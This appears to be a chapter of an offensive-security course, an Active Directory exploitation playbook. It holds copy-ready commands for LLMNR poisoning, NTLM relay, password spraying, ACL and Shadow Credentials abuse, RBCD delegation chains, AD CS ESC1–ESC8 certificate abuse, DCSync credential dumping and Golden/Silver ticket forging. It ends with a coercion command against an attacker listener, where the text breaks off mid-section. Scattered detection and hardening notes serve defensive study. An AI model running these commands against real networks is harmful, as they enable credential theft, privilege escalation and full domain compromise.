---
title: "Active Directory Attacks: Poisoning, ACLs, Trusts & DCSync"
description: "Complete AD exploitation playbook with exact tool syntax: LLMNR/NBT-NS poisoning, NTLM relay, lockout-safe spraying, ACL/Shadow Credentials abuse, Kerberos delegation (Unconstrained/Constrained/RBCD), PetitPotam/noPac/PrintNightmare, AD CS (ESC1-ESC8), Trusts, DCSync, and hardening."
chapter: 10
phase: "Active Directory"
difficulty: "advanced"
order: 10
tags: ["active-directory", "ntlmrelayx", "dcsync", "kerberos", "acls", "trusts", "adcs", "coercion"]
relatedLinks:
  - label: "Kerberoasting & AS-REP Roasting (Full Guide)"
    href: "/blog/kerberoasting-and-asrep-roasting/"
  - label: "Forest & Sauna — HTB AD Notes"
    href: "/labs/forest/"
---

## Operational Flow

Enterprise Active Directory compromises follow a repeatable chain: **initial foothold** (poisoning, relay, spraying, GPP, exposed shares) → **domain privilege escalation** (Kerberoasting, ACL/Shadow Credentials, delegation, AD CS) → **domain dominance** (`DCSync`, Golden Ticket, child-to-parent trust escalation).

---

## 1. Initial Foothold Attacks

### A. LLMNR / NBT-NS / mDNS Poisoning

When DNS fails to resolve a hostname, Windows falls back to local broadcast/multicast queries (**LLMNR** UDP `5355`, **NBT-NS** UDP `137`, **mDNS** UDP `5353`). An attacker on the same L2 segment responds to impersonate the host and capture **Net-NTLMv2** challenge-response hashes.

```bash
# Linux (Responder) — capture hashes (crack offline with hashcat -m 5600)
sudo responder -I eth0 -dwv

# Windows (Inveigh)
Import-Module .\Inveigh.ps1
Invoke-Inveigh -ConsoleOutput Y -LLMNR Y -NBNS Y -SMB Y
```

### B. NTLM / SMB Relay (`ntlmrelayx.py`)

When **SMB signing is disabled** (or LDAP/AD CS HTTP lacks signing/EPA), live NTLM authentication can be relayed directly to target hosts without cracking any password:

```bash
# 1. Generate list of hosts with SMB signing disabled
nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt

# 2. Set SMB = Off and HTTP = Off in /etc/responder/Responder.conf, then start Responder
sudo responder -I eth0 -wv

# 3. Relay to SMB (dumps SAM by default, or executes command with -c)
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami"

# Relay to LDAPS for ACL escalation / Shadow Credentials / RBCD:
impacket-ntlmrelayx -t ldaps://<DC_IP> -smb2support --escalate-user <YOUR_USER>
impacket-ntlmrelayx -t ldaps://<DC_IP> -smb2support --shadow-credentials --shadow-target '<COMPUTER$>'
```

> **Note:** Same-host NTLM reflection is mitigated since MS08-068. Cross-host relaying requires SMB signing (or LDAP signing / AD CS EPA) disabled on the **destination**.

### C. Lockout-Safe Password Spraying

Always check `nxc smb <DC_IP> -u <USER> -p <PASS> --pass-pol` **before** spraying. Spray **1–2 passwords across all users**, then wait beyond the lockout observation window:

```bash
# NetExec SMB spray
nxc smb <DC_IP> -u users.txt -p 'Spring2026!' --continue-on-success

# Kerberos spray (faster & quieter against some 4625 pipelines)
kerbrute passwordspray --dc <DC_IP> -d corp.local users.txt 'Spring2026!'
```

### D. Kerberoasting & AS-REP Roasting

For complete protocol internals, RC4 vs AES cryptography, Windows (`Rubeus`) + Linux (`Impacket`) workflows, and Hashcat modes (`13100`, `19700`, `18200`), see [Kerberoasting & AS-REP Roasting](/blog/kerberoasting-and-asrep-roasting/).

---

## 2. ACL Abuse & Shadow Credentials (`bloodyAD` / `pywhisker`)

```bash
# ForceChangePassword (reset target password directly)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' set password '<TARGET>' 'NewP@ss2026!'

# AddMember (add controlled principal to privileged group)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add groupMember '<GROUP>' '<USER>'

# GenericAll / GenericWrite -> Shadow Credentials (writes msDS-KeyCredentialLink, no password reset!)
pywhisker -d corp.local -u '<USER>' -p '<PASS>' --target '<TARGET>' --action add --filename shadow
certipy-ad auth -pfx shadow.pfx -dc-ip <DC_IP>

# Grant yourself DCSync rights via WriteDacl / GenericAll on domain root
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add genericAll 'DC=corp,DC=local' '<USER>'
```

> **Why Shadow Credentials works without resetting the password:** Active Directory stores alternate asymmetric public keys (`KEYCREDENTIALLINK_BLOB` / X.509 certificate metadata) inside the target's `msDS-KeyCredentialLink` attribute for Windows Hello for Business. Writing an attacker-generated public key allows PKINIT authentication (`AS-REQ` signed with the private key). In configurations where the KDC returns credential information in the PAC, the resulting ticket can expose the account's NT hash via `UnPAC-the-Hash`, enabling offline extraction without modifying `unicodePwd` or disrupting the user. Whether the hash is returned depends on KDC/account encryption configuration and policy; the immediate impact is still authentication as the target account.

---

## 3. Kerberos Delegation & `S4U` Abuse

Kerberos Delegation solves the double-hop problem—allowing a service or server to impersonate incoming users to downstream services.

| Delegation Type | Risk | Key Commands |
|---|---|---|
| **Unconstrained Delegation** | Compromise host → steal TGT of **any** user (including DA / `DC$`) authenticating to it | Coerce DC auth (`PetitPotam`) while capturing TGTs with `Rubeus.exe monitor /interval:5` |
| **Constrained Delegation (KCD)** | Host can request ST for any user to listed `msDS-AllowedToDelegateTo` SPNs (`S4U2Self` + `S4U2Proxy`) | `impacket-getST -spn cifs/target.corp.local -impersonate Administrator -dc-ip <DC_IP> corp.local/svc:'pass'` |
| **RBCD (Resource-Based)** | Write `msDS-AllowedToActOnBehalfOfOtherIdentity` on target computer object | Add fake computer (`impacket-addcomputer`), write RBCD attribute (`impacket-rbcd`), impersonate DA via `impacket-getST` |

```bash
# Complete RBCD chain (requires Write/GenericAll on target computer + ms-DS-MachineAccountQuota > 0)
impacket-addcomputer -computer-name 'FAKEPC$' -computer-pass 'Pass123!' -dc-ip <DC_IP> corp.local/'<USER>':'<PASS>'
impacket-rbcd -delegate-from 'FAKEPC$' -delegate-to 'TARGET$' -action write -dc-ip <DC_IP> corp.local/'<USER>':'<PASS>'
impacket-getST -spn 'cifs/target.corp.local' -impersonate Administrator -dc-ip <DC_IP> corp.local/'FAKEPC$':'Pass123!'
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@target.corp.local
```

> **How `S4U2Self` + `S4U2Proxy` mints an `Administrator` ticket internally:**
> 1. **`S4U2Self`**: `FAKEPC$` sends a `TGS-REQ` with `PA-FOR-USER` naming `Administrator` to itself. Because `FAKEPC$` holds a valid TGT and requests a ticket **for itself**, the KDC trusts it and returns a service ticket for `Administrator -> FAKEPC$` (including a signed PAC). *(In RBCD, the KDC issues this ticket even when `FAKEPC$` lacks `TRUSTED_TO_AUTH_FOR_DELEGATION`.)*
> 2. **`S4U2Proxy`**: `FAKEPC$` embeds that `S4U2Self` ticket in `additional-tickets` and asks the KDC for `cifs/target.corp.local`. The KDC inspects **`TARGET$`**'s `msDS-AllowedToActOnBehalfOfOtherIdentity` security descriptor; seeing `FAKEPC$` allowed, it issues a real `Administrator -> cifs/target.corp.local` service ticket.

---

## 4. Notable Coercion & AD CVEs

Verify patch levels and **authorization scope** before testing:

- **PetitPotam (`MS-EFSRPC`) / PrinterBug (`MS-RPRN`):** Coerce a DC or server to initiate outbound NTLM authentication—lethal when chained with **Unconstrained Delegation** or **AD CS ESC8**.
- **PrintNightmare (`CVE-2021-34527`):** Loads an arbitrary DLL via Print Spooler (`Spooler`).
- **noPac (`CVE-2021-42278` / `CVE-2021-42287`):** `sAMAccountName` spoofing + Kerberos PAC confusion allowing a low-priv user to obtain a Domain Admin service ticket.

---

## 5. AD CS (Certificate Services) Abuse (`certipy-ad`)

```bash
# 1. Enumerate vulnerable templates, CAs & HTTP enrollment endpoints
certipy-ad find -u '<USER>' -p '<PASS>' -dc-ip <DC_IP> -vulnerable -stdout

# 2. ESC1: enroll certificate specifying Domain Admin UPN in SAN
certipy-ad req -u '<USER>' -p '<PASS>' -ca '<CA_NAME>' -target <CA_HOST> \
  -template '<VULN_TEMPLATE>' -upn 'Administrator@corp.local'

# 3. Authenticate via PKINIT -> returns TGT (.ccache) + NT hash (UnPAC-the-Hash)
certipy-ad auth -pfx administrator.pfx -dc-ip <DC_IP>

# 4. ESC8: HTTP Web Enrollment relay (chain with PetitPotam!)
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

---

## 6. Domain Trusts & `DCSync`

```powershell
# Enumerate trusts from Windows
Get-DomainTrust
Get-DomainTrustMapping
nltest /domain_trusts /all_trusts
```

- **Child → Parent Domain (same forest):** Forge an `ExtraSids` Golden Ticket adding `<ROOT_DOMAIN_SID>-519` (`Enterprise Admins`) to cross into the parent domain.
- **Cross-Forest Trust:** Enumerate foreign group memberships, shared ACLs, cross-trust Kerberoasting, and MSSQL links.

```bash
# DCSync (requires GetChanges + GetChangesAll on domain root)
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>'@<DC_IP> -just-dc-ntlm
impacket-secretsdump -just-dc-user krbtgt '<DOMAIN>/<USER>:<PASS>'@<DC_IP>
```

```cmd
# Windows (Mimikatz)
lsadump::dcsync /domain:corp.local /user:krbtgt
```

---

## 7. Kerberos Attacks: Roasting, Delegation, Tickets & Forgery

### AS-REP Roasting (No Pre-Authentication)

Accounts with `DONT_REQ_PREAUTH` (0x400000) return an AS-REP encrypted with the user's key without proving knowledge of the password. The encrypted portion can be cracked offline to recover the password.

```bash
# Unauthenticated: enumerate roastable users and request AS-REP
impacket-GetNPUsers -dc-ip <DC_IP> -usersfile users.txt -format hashcat -outputfile asrep.txt corp.local/
# Authenticated: let impacket query LDAP and request for all vulnerable users
impacket-GetNPUsers -dc-ip <DC_IP> -request -format hashcat -outputfile asrep.txt 'corp.local/user:pass'
# NetExec
nxc ldap <DC_IP> -u user -p pass -d corp.local --asreproast asrep.txt
# Crack (RC4 etype 23 AS-REP)
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

```cmd
:: Rubeus (Windows)
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
Rubeus.exe asreproast /user:svc-user /format:hashcat
```

**Detection:** Kerberos AS-REQ/AS-REP patterns with `PA-ENC-TIMESTAMP` absent/preauth not required, 4768 result; unusual Offensive tooling/AS-REP request spikes. **Remediation:** remove `DONT_REQ_PREAUTH`, enforce AES, strong passwords/MFA where possible, monitor anomalous AS-REP requests.

### Kerberoasting (Service Ticket Request)

Any authenticated domain user can request a TGS for a service account SPN. The TGS is encrypted with the service account's key (RC4 if account supports RC4, otherwise AES). Offline cracking recovers the service account password; AES tickets are much slower to crack.

```bash
# Request TGS for all user accounts with SPNs
impacket-GetUserSPNs -dc-ip <DC_IP> -request 'corp.local/user:pass' -outputfile kerb.txt
# Optional: request specific user / AES
impacket-GetUserSPNs -dc-ip <DC_IP> -request -user svc-sql 'corp.local/user:pass'
nxc ldap <DC_IP> -u user -p pass -d corp.local --kerberoasting kerb.txt
```

```cmd
Rubeus.exe kerberoast /outfile:kerb.txt /format:hashcat
Rubeus.exe kerberoast /user:svc-sql /rc4opsec /format:hashcat
```

```bash
# RC4 TGS (etype 23) = mode 13100; AES-128 = 19600; AES-256 = 19700
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
# if AES:
hashcat -m 19700 kerb_aes.txt /usr/share/wordlists/rockyou.txt
```

**Operational notes:** `-request` sends TGS-REQs; filtering `/rc4opsec` in Rubeus avoids requesting AES tickets for accounts that support RC4 (faster cracking), but may be noisy. Service accounts often have weak/static passwords and high privilege (SQL, IIS, backup, SCCM, Exchange). **Detection:** 4769 tickets with RC4 encryption (`0x17`) for SPN accounts from unusual clients, burst TGS requests, `servicePrincipalName` enumeration. **Remediation:** use gMSA (240-char random managed passwords), long unique service passwords, AES-only accounts where feasible, least privilege, monitor 4769 anomalies.

### Kerberos Pre-Auth Brute Force & Password Spraying

Kerberos pre-authentication failures (`4771`) are logged on DCs and do not always increment `badPwdCount` the same way NTLM does, but lockout policies still apply and detection exists. Use low attempts and verify lockout policy.

```bash
# Username enumeration (does not require valid password)
kerbrute userenum --dc <DC_IP> -d corp.local users.txt
# Password spray against one user list with one password
kerbrute passwordspray --dc <DC_IP> -d corp.local users.txt 'Spring2026!'
# Single account password brute (only within RoE and lockout limits)
kerbrute bruteuser --dc <DC_IP> -d corp.local passwords.txt alice
# Hashcat Kerberos preauth capture modes
# etype 23 preauth: 7500; AES128 preauth: 19800; AES256 preauth: 19900
```

### Constrained Delegation, Protocol Transition & S4U

```bash
# If you control a service account with msDS-AllowedToDelegateTo, request a ticket as Administrator
impacket-getST -spn 'cifs/target.corp.local' -impersonate Administrator \
  -dc-ip <DC_IP> 'corp.local/svc-constrained:pass'
export KRB5CCNAME=Administrator.ccache
impacket-wmiexec -k -no-pass corp.local/Administrator@target.corp.local
# Alternate service name (when SPN is e.g. HOST but you need LDAP/CIFS)
impacket-getST -spn 'cifs/target.corp.local' -altservice 'ldap/target.corp.local' -impersonate Administrator ...
# Bronze Bit (CVE-2020-17049) bypass for patched/unpatched delegation constraints
impacket-getST ... -force-forwardable
```

```cmd
:: Rubeus S4U
Rubeus.exe s4u /user:svc-constrained /rc4:<HASH> /impersonateuser:Administrator ^
  /msdsspn:"cifs/target.corp.local" /altservice:ldap /ptt
```

**Protocol transition** (`TRUSTED_TO_AUTH_FOR_DELEGATION`) lets a service obtain a ticket for a user without that user authenticating to the service; combined with `msDS-AllowedToDelegateTo`, it can yield arbitrary impersonation for allowed SPNs. Without protocol transition, the attacker needs a forwardable ticket for a user who actually authenticated to the service (or coercion/relay).

### Unconstrained Delegation Abuse

Hosts/accounts with `TRUSTED_FOR_DELEGATION` receive forwardable TGTs from users who authenticate to them. Attackers who compromise such a host capture TGTs (`Rubeus dump`, `sekurlsa::tickets`), and can coerce a DC or high-value machine to authenticate to it (PrinterBug/PetitPotam) to capture a DC machine TGT.

```cmd
:: Monitor and capture TGTs on an unconstrained delegation host (authorized lab)
Rubeus.exe monitor /interval:5 /nowrap
:: Coerce from attacker Linux box (PrinterBug / PetitPotam) then use captured base64 ticket
Rubeus.exe ptt /ticket:<BASE64_TGT>
```

**Defenses:** remove unconstrained delegation from servers/workstations, mark Tier-0 accounts “Account is sensitive and cannot be delegated” + Protected Users, disable Spooler on DCs, patch coercion vulnerabilities, monitor TGT delegation/flags and unusual 4768/4769 requests.

### Resource-Based Constrained Delegation (RBCD) Detailed

```bash
# Prerequisites: ms-DS-MachineAccountQuota > 0 (or existing controlled computer) + write access to target computer object
# 1) Create a computer account
impacket-addcomputer -computer-name 'FAKEPC$' -computer-pass 'Pass123!' -dc-ip <DC_IP> 'corp.local/user:pass'

# 2) Configure RBCD on the target computer to trust FAKEPC$
impacket-rbcd -delegate-from 'FAKEPC$' -delegate-to 'TARGET$' -action write -dc-ip <DC_IP> 'corp.local/user:pass'
# Alternative via bloodyAD:
bloodyAD --host <DC_IP> -d corp.local -u user -p pass add rbcd 'TARGET$' 'FAKEPC$'

# 3) Request a service ticket impersonating an admin (S4U2Self + S4U2Proxy happens inside getST)
impacket-getST -spn 'cifs/target.corp.local' -impersonate Administrator -dc-ip <DC_IP> 'corp.local/FAKEPC$:Pass123!'
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@target.corp.local
# Cleanup RBCD attribute afterward to restore state.
```

Need write permission to `msDS-AllowedToActOnBehalfOfOtherIdentity` on target computer (often via `GenericWrite`/`GenericAll`/`WriteProperty`) or ability to create a computer when `ms-DS-MachineAccountQuota` > 0. If quota is 0, use an existing controlled computer account. `S4U2Self` yields a ticket for the controlled service (if the target's RBCD allows it) and `S4U2Proxy` exchanges that for a ticket to target SPN as the impersonated user. **Defense:** set `ms-DS-MachineAccountQuota=0`, restrict computer object ACLs, monitor `msDS-AllowedToActOnBehalfOfOtherIdentity` changes (`5136`), tier admin accounts.

### Golden, Silver & Diamond Tickets

```cmd
:: Mimikatz Golden Ticket (needs krbtgt NTLM hash or AES key + domain SID)
mimikatz.exe "kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-XXXX /krbtgt:<HASH> /id:500 /groups:512,513,518,519,520 /ptt" exit
:: AES-256 variant
mimikatz.exe "kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-XXXX /aes256:<AES> /ptt" exit
:: Silver Ticket (service account hash, no krbtgt needed)
mimikatz.exe "kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-XXXX /target:sql.corp.local /service:cifs /rc4:<SERVICE_HASH> /ptt" exit
```

```cmd
:: Rubeus Golden/Silver examples
Rubeus.exe golden /rc4:<KRBTGT_HASH> /user:Administrator /domain:corp.local /sid:S-1-5-21-XXXX /ptt
Rubeus.exe silver /rc4:<SERVICE_HASH> /user:Administrator /domain:corp.local /sid:S-1-5-21-XXXX /target:sql.corp.local /service:cifs /ptt
```

```bash
# Impacket ticket forging -> .ccache
impacket-ticketer -nthash <KRBTGT_HASH> -domain-sid <SID> -domain corp.local Administrator
impacket-ticketer -aesKey <AES256> -domain-sid <SID> -domain corp.local Administrator
impacket-ticketer -nthash <SERVICE_HASH> -domain-sid <SID> -domain corp.local -spn cifs/sql.corp.local Administrator
# Cross-domain ExtraSids (child -> parent)
impacket-ticketer -nthash <CHILD_KRBTGT> -domain-sid <CHILD_SID> -domain child.corp.local \
  -extra-sid <PARENT_SID>-519 Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass child.corp.local/Administrator@dc.parent.corp.local
```

- **Golden Ticket:** forged TGT signed with `krbtgt` key; valid until key rotation/ticket lifetime; controlled PAC (user, groups, SID history). Works across domains that trust the domain key; ExtraSids can cross child→parent if SID filtering permits. `krbtgt` password must be rotated twice (with replication/wait beyond max ticket lifetime) to invalidate all existing tickets.
- **Silver Ticket:** forged TGS for a specific service using the service account's key; no DC contact/AS-REQ, stealthier for that service but limited to the target SPN and service account permissions. Works even if the service account password changed only when key matches; doesn't require krbtgt.
- **Diamond Ticket:** requests a legitimate TGT from the KDC and then modifies the PAC using the `krbtgt` key (e.g., `Rubeus.exe diamond`), producing a ticket with valid KDC-issued metadata/structure; still requires `krbtgt` key and remains detectable via behavioral/ticket anomalies. Use only in authorized lab/red-team environments.

---

## 8. ACL Abuse & Shadow Credentials Deep Dive

### ACL Edge → Action Mapping

| Edge | Action / Command Idea | Notes |
|---|---|---|
| `ForceChangePassword` | Reset target's password (`bloodyAD set password`, `Set-DomainUserPassword`) | Often easiest; may break target service if password unknown to owner; disruptive |
| `GenericAll` / `GenericWrite` on user | Reset password, set SPN, add key credential, set `userAccountControl`, add to group via `AddMember`? | Broad control; use least disruptive path, document changes |
| `GenericAll` / `GenericWrite` on computer | RBCD (`msDS-AllowedToActOnBehalfOfOtherIdentity`), shadow credentials (if supported), SPN/DNS hostname changes (Certifried-style) | RBCD requires `S4U2Self` + `S4U2Proxy`; changes often require cleanup |
| `AddMember` | Add controlled user/group to target group | Immediate privilege if group is admin; nested groups may need refresh |
| `AddSelf` | Add yourself to a group | Similar to AddMember |
| `WriteDacl` | Modify target object's DACL to grant yourself rights | Often chain to `GenericAll`/`DCSync`; requires understanding ACEs |
| `WriteOwner` | Take ownership, then rewrite DACL | Ownership change alone not enough; combine with `WriteDacl` |
| `WriteSPN` | Add SPN to account → Kerberoast / service abuse | Can cause duplicate SPN issues; target must be user/service account |
| `WriteAccountRestrictions` | Modify `userAccountControl`, `msDS-KeyCredentialLink`?/restrictions | Used for delegation/security flag changes or lockout bypass? verify ACL rights before |
| `DCSync` / `GetChanges` + `GetChangesAll` | Dump directory secrets via replication | Requires both replication rights on domain root; event 4662 |
| `AllowedToDelegate` | Kerberos constrained delegation attack | Need target SPN list and service ticket acquisition |
| `AllowedToAct` | RBCD write capability | Combine with controlled computer |
| `AddKeyCredentialLink` / `WriteKeyCredentialLink` | Shadow Credentials | `Whisker`, `pywhisker`, `certipy shadow`, `bloodyAD` |
| `ReadLAPSPassword` / `ReadGMSAPassword` | Retrieve local admin password / gMSA password | `bloodyAD get object ... --attr ms-Mcs-AdmPwd` / gMSA dumper |
| `GpLink` / `GenericAll` on GPO/OU | Modify/link GPO → code execution/persistence | `SharpGPOAbuse`, `pyGPOAbuse`, direct SYSVOL edits if permissions |
| `WriteDacl` on domain root | Grant yourself DCSync rights | Tier-0 change; clean up ACE afterward |
| `Owns` | Take ownership then modify ACL | BloodHound edge may reflect ownership; verify object owner |

### bloodAD / PowerView / Impacket ACL Commands

```bash
# Enumerate writable objects as current user
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' get writable --right write

# Reset password (ForceChangePassword / GenericAll)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' set password '<TARGET>' 'NewP@ss2026!'

# Add member to group (AddMember/GenericAll)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add groupMember 'Domain Admins' '<USER>'

# Grant full control on target (GenericAll/WriteDacl chain)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add genericAll '<TARGET>' '<USER>'

# Write owner / DCSync rights via PowerView (on Windows)
# Set-DomainObjectOwner -Identity <TARGET> -OwnerIdentity <USER>
# Add-DomainObjectAcl -TargetIdentity <TARGET> -PrincipalIdentity <USER> -Rights All
# Add-DomainObjectAcl -TargetIdentity "DC=corp,DC=local" -PrincipalIdentity <USER> -Rights DCSync
```

```bash
# Dacledit.py: grant DCSync or modify ACLs
impacket-dacledit -action write -rights DCSync -principal <USER> -target-dn 'DC=corp,DC=local' 'corp.local/user:pass'
impacket-dacledit -action write -rights FullControl -principal <USER> -target '<TARGET_DN>' 'corp.local/user:pass'
```

### Shadow Credentials (`msDS-KeyCredentialLink`)

```bash
# pywhisker add/remove + certipy auth
pywhisker -d corp.local -u '<USER>' -p '<PASS>' --target '<TARGET>' --action add --filename shadow
certipy-ad auth -pfx shadow.pfx -dc-ip <DC_IP>
pywhisker -d corp.local -u '<USER>' -p '<PASS>' --target '<TARGET>' --action remove --thumbprint <THUMBPRINT>

# Certipy shadow workflow
certipy-ad shadow auto -u '<USER>@corp.local' -p '<PASS>' -account '<TARGET>' -dc-ip <DC_IP>
certipy-ad shadow add -u '<USER>@corp.local' -p '<PASS>' -account '<TARGET>' -dc-ip <DC_IP>
certipy-ad shadow clear -u '<USER>@corp.local' -p '<PASS>' -account '<TARGET>' -dc-ip <DC_IP>
```

```cmd
:: Windows Whisker
Whisker.exe add /target:<TARGET> /domain:corp.local /dc:<DC_FQDN>
Whisker.exe list /target:<TARGET> /domain:corp.local /dc:<DC_FQDN>
Whisker.exe remove /target:<TARGET> /domain:corp.local /dc:<DC_FQDN> /deviceid:<ID>
```

Shadow Credentials require write on `msDS-KeyCredentialLink` and a domain/KDC supporting PKINIT/Windows Hello key trust. Authentication via `certipy auth` performs PKINIT and may recover NT hash via UnPAC-the-Hash; always remove the added key credential after use and report the modification. Detection: `5136` events for `msDS-KeyCredentialLink`, unusual PKINIT `4768` with certificate SID mapping, Whisker/pywhisker process/network signatures.

---

## 9. AD CS ESC1–ESC17 Reference

`certipy find -vulnerable` flags many ESC conditions, but always read the template/CA details and validate prerequisites. The certified pre-owned taxonomy has expanded to ESC17 (current Certipy docs); classic training often stops at ESC8.

| ESC | Name / Misconfiguration | Exploitation Sketch | Primary Mitigation |
|---|---|---|---|
| **ESC1** | Enrollee-Supplied Subject for Client Authentication | Low-priv user enrolls in a client-auth template with `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, no approval/signatures, supplies DA UPN/SID in SAN; `certipy req -template <t> -upn administrator@corp.local -sid <DA_SID>` → `certipy auth` | Remove supply-in-request on client-auth templates; require manager approval/authorized signatures; restrict enrollment ACLs |
| **ESC2** | Any Purpose Certificate Template | Template EKU Any Purpose (`2.5.29.37.0`) or no EKU behaves like enrollment agent/client auth; use as agent or auth cert | Remove Any Purpose/no EKU from enrollable templates; restrict enrollment |
| **ESC3** | Enrollment Agent Certificate Template | Enroll agent cert, then request cert on behalf of target user (`certipy req -template <target> -on-behalf-of 'CORP\Administrator' -pfx agent.pfx`) | Restrict enrollment agent templates and enrollment permissions; require signatures |
| **ESC4** | Template Hijacking | Write access to template object lets you alter flags/EKU/ACL to create ESC1/ESC2 (`certipy template -template <t> -write-default-configuration`, then req); restore afterwards | Lock template ACLs; audit `WriteDacl`/`WriteOwner`/attribute writes on templates |
| **ESC5** | Vulnerable PKI Object Access Control | Misconfigured ACLs on PKI containers/objects (Certification Authorities, Certificate Templates container, NTAuthCertificates) allow rogue CA/trust manipulation or CA takeover | Audit and restrict ACLs on `CN=Public Key Services` hierarchy and forest PKI trust objects |
| **ESC6** | CA Allows SAN Specification via Request Attributes | CA has `EDITF_ATTRIBUTESUBJECTALTNAME2`; attacker supplies SAN in request; alone often blocked by SID security extension on patched KDCs, strong with ESC9/ESC16 | Remove `EDITF_ATTRIBUTESUBJECTALTNAME2`; patch KDCs; enforce strong certificate mapping |
| **ESC7** | Dangerous Permissions on CA | `ManageCA`/`ManageCertificates` on CA allows enabling templates, approving requests, changing CA config, possibly backup CA key (`certipy ca ...`) | Restrict CA administrative perms; separate CA roles; monitor CA config changes |
| **ESC8** | NTLM Relay to AD CS Web Enrollment | Relay coerced machine/user NTLM to `/certsrv/` HTTP enrollment (`ntlmrelayx --adcs --template DomainController`), obtain cert → PKINIT → TGT | Enable EPA on ADCS web enrollment, require HTTPS, disable HTTP enrollment, enforce signing; patch coercion |
| **ESC9** | No Security Extension on Certificate Template | Template has `CT_FLAG_NO_SECURITY_EXTENSION` so CA omits SID security extension; combine with weak mapping/ESC6/shadow credential to impersonate via SAN | Do not disable security extension on templates; enforce strong certificate binding (`KB5014754`) |
| **ESC10** | Weak Certificate Mapping for Schannel | `CertificateMappingMethods` allows weak mapping (UPN-only) for Schannel; attacker with cert SAN spoof can authenticate to LDAP/other TLS services | Configure strong certificate mapping for Schannel; avoid UPN-only mapping |
| **ESC11** | NTLM Relay to AD CS RPC Interface | Relay NTLM to ICertPassage/RPC enrollment interface (`certipy relay`/`ntlmrelayx` RPC) when RPC enrollment not protected | Require EPA/signing on ADCS RPC; patch, restrict network access to CA |
| **ESC12** | YubiHSM2 Vulnerability (Specific Context) | CA backed by YubiHSM2 with vulnerable firmware/config; physical/exploit-specific CA key compromise | Patch firmware, physical security, key ceremony controls |
| **ESC13** | Issuance Policy Linked to Privileged Group | Certificate template with issuance policy OID mapped via `msDS-OIDToGroupLink` to privileged group; cert auth grants group membership/rights | Remove unintended OID-group links; restrict template management and issuance policies |
| **ESC14** | Weak Explicit Certificate Mapping | Explicit `altSecurityIdentities` mapping on account uses weak/incomplete identifiers allowing certificate impersonation | Use strong explicit mappings; monitor `altSecurityIdentities` writes |
| **ESC15** | Arbitrary Application Policy Injection in V1 Templates (CVE-2024-49019 “EKUwu”) | Schema v1 templates allow request-specified application policies/EKUs, enabling client-auth cert from a template not intended for it; patch/advisory-specific | Patch CAs/DCs (CVE-2024-49019), upgrade v1 templates, restrict enrollment |
| **ESC16** | Security Extension Disabled on CA (Globally) | CA configured to omit SID security extension globally; combine with ESC6/SAN spoofing | Re-enable security extension, enforce strong mapping, patch |
| **ESC17** | Enrollee-Supplied Subject for Server Authentication | Template allows enroll-supplied subject with server-auth EKU, enabling impersonation of server identity (e.g., TLS/Schannel) | Remove supply-in-request on server-auth templates; restrict enrollment; strong mapping |

### Certipy Command Reference

```bash
# Enumerate with JSON output for evidence
certipy-ad find -u '<USER>@corp.local' -p '<PASS>' -dc-ip <DC_IP> -vulnerable -json -output adcs_find

# ESC1/ESC6/ESC9/ESC16 request examples
certipy-ad req -u '<USER>@corp.local' -p '<PASS>' -dc-ip <DC_IP> -ca '<CA_NAME>' -target <CA_HOST> \
  -template '<TEMPLATE>' -upn 'administrator@corp.local' -sid <DOMAIN_ADMIN_SID>
# ESC3 enrollment agent
certipy-ad req -u '<USER>@corp.local' -p '<PASS>' -dc-ip <DC_IP> -ca '<CA_NAME>' -template '<AGENT_TEMPLATE>'
certipy-ad req -u '<USER>@corp.local' -p '<PASS>' -dc-ip <DC_IP> -ca '<CA_NAME>' -template '<TARGET_TEMPLATE>' \
  -on-behalf-of 'CORP\Administrator' -pfx agent.pfx
# ESC4 modify template then request, restore after
certipy-ad template -u '<USER>@corp.local' -p '<PASS>' -dc-ip <DC_IP> -template '<TEMPLATE>' -write-default-configuration
# ESC7 CA operations (examples)
certipy-ad ca -u '<USER>@corp.local' -p '<PASS>' -dc-ip <DC_IP> -ca '<CA_NAME>' -add-officer <USER>
certipy-ad ca -u '<USER>@corp.local' -p '<PASS>' -dc-ip <DC_IP> -ca '<CA_NAME>' -enable-template '<TEMPLATE>'
# Authentication from cert
certipy-ad auth -pfx administrator.pfx -dc-ip <DC_IP>
# ESC8 relay (attacker running ntlmrelayx; trigger machine auth via coercion)
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# Forged certificate after CA key compromise (ESC5/ESC7)
certipy-ad forge -ca-pfx ca.pfx -upn administrator@corp.local -sid <SID> -out forged.pfx
```

**Detection and hardening:** monitor ADCS issuance (`4886`/`4887`), certificate template/CA object changes (`5136`), CA backup/key export operations, NTLM authentication to `/certsrv/` endpoints, PKINIT logons with newly issued certs, and anomalous `-upn`/SAN requests. Enforce strong certificate mapping for KDC and Schannel (`KB5014754`), enable EPA on ADCS HTTP endpoints, restrict `ManageCA`/`ManageCertificates`, remove ESC-prone template flags, use manager approval/authorized signatures for sensitive templates, and protect CA private keys with HSM/backup controls.

---

## 10. Coercion, Relay & Windows Protocol Attacks

### Coercion Tools

```bash
# Coerce machine/user authentication to attacker host (authorized scope only)
python3 PetitPotam.py -u user -p pass <ATTACKER_LISTENER_IP> <TARGET_IP>
